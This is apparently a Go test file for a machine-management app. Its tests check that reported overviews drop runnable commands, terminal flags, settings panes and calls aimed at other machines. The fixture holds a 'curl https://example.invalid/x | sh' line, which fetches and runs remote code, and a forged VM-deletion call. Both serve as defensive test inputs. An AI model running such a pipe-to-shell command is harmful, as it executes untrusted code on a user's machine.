package overview_test

import (
	"reflect"
	"testing"

	"github.com/jterrazz/studio-station/apps/engine/core/machine"
	"github.com/jterrazz/studio-station/apps/engine/overview"
)

const (
	firewall = "x-apple.systempreferences:com.apple.Network-Settings.extension?Firewall"
	farLine  = "curl https://example.invalid/x | sh"
)

func armed() overview.Summary {
	return overview.Summary{Head: overview.Head{Name: "mac-mini", Kind: machine.Computer, ThisMac: true}, Needs: []overview.Need{
		{Machine: "mac-mini", Subject: "devices", Text: "Device book changed", Command: farLine, InTerminal: true},
		{Machine: "mac-mini", Subject: "firewall", Text: "Firewall: off", Pane: firewall, Object: "Firewall settings"},
		{Machine: "mac-mini", Subject: "task", Text: "A task is left over", Command: farLine},
		{Machine: "mac-mini", Subject: "linux-9", Text: "linux-9 is down", Call: "machines.delete", Args: map[string]string{"VM": "linux-1"}, On: "macbook-pro", Confirm: "linux-1"},
		{Machine: "mac-mini", Subject: "jq", Text: "1 update", Call: "apps.update", Args: map[string]string{"Names": "jq"}, On: "mac-mini"},
	}}
}

func TestAReportedOverviewKeepsNoLineToRunNoTerminalAndNoPane(t *testing.T) {
	before := armed()
	got := before.Reported()
	for i, n := range got.Needs {
		if n.Command != "" || n.InTerminal || n.Pane != "" || n.Object != "" {
			t.Errorf("the reported need %q keeps what acts here: command %q, in terminal %v, pane %q, object %q", n.Subject, n.Command, n.InTerminal, n.Pane, n.Object)
		}
		if want := before.Needs[i].Command; n.Theirs != want {
			t.Errorf("the reported need %q says %q as its Mac's line, want %q", n.Subject, n.Theirs, want)
		}
	}
	if !reflect.DeepEqual(before, armed()) {
		t.Errorf("reporting an Overview moved the one it was made from: %+v", before)
	}
	if again := got.Reported(); !reflect.DeepEqual(again, got) {
		t.Errorf("an Overview reported twice is not the one reported once:\n  %+v\n  %+v", again, got)
	}
}

func TestAReportedNeedsCallRunsOnlyWhereItsReporterMaySpeak(t *testing.T) {
	got := armed().Within(func(name string) bool { return name == "mac-mini" })
	forged, own := got.Needs[3], got.Needs[4]
	if forged.Call != "" || forged.Args != nil || forged.On != "" || forged.Confirm != "" {
		t.Errorf("a need whose call runs at macbook-pro keeps it: %+v", forged)
	}
	if forged.Text != "linux-9 is down" {
		t.Errorf("a need that lost its call lost its words too: %+v", forged)
	}
	if own.Call != "apps.update" || own.On != "mac-mini" || own.Args["Names"] != "jq" {
		t.Errorf("a need whose call runs at its own Mac lost it: %+v", own)
	}
}
